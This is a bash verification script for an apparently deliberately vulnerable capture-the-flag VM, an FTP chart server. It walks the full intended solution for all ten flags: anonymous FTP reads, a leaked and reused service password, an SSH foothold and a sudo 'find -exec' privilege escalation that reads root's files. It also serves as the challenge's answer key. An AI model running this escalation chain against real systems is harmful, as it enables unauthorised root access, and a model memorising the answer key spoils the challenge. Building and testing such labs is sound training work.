#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/PASV-port quirks of this particular qemu test rig never matter --
# what's tested is the same thing a real player would reach once this
# is exported and imported with real (bridged/host-only) networking.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2212
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SVC_PASSWORD="Fathom2024!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'fathomline-noob-chartserver:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

# Make sure the guest has curl + sshpass to test against its own loopback.
SSH "command -v curl >/dev/null 2>&1 || sudo apt-get install -y -qq curl >/dev/null 2>&1"
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"

echo "== Flag 1-2: anonymous FTP, public charts dir =="
F1=$(SSH "curl -s --ftp-pasv ftp://localhost/charts/welcome.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"
F2=$(SSH "curl -s --ftp-pasv ftp://localhost/charts/vessel_roster.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"

echo "== Flag 3-4: unlisted-but-reachable-by-name archive dir =="
F3=$(SSH "curl -s --ftp-pasv ftp://localhost/archive/readme.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 3 "$F3"
F4=$(SSH "curl -s --ftp-pasv ftp://localhost/archive/backup_svc_charts.cfg.bak" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"

echo "== Flag 5: restricted FTP login as svc_charts, gated on the leaked credential =="
F5=$(SSH "curl -s --ftp-pasv -u svc_charts:'$SVC_PASSWORD' ftp://localhost/engineering_memo.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the same reused credential =="
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_charts@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_charts@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'find' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_charts@localhost \"sudo find /var/log/bridge_ops.log -exec cat {} \\;\"" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flag 9-10: the same 'find' escape, reading root's own files =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_charts@localhost \"sudo find /root/decommission_notes.txt -exec cat {} \\;\"" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 9 "$F9"
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_charts@localhost \"sudo find /root/root.txt -exec cat {} \\;\"" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
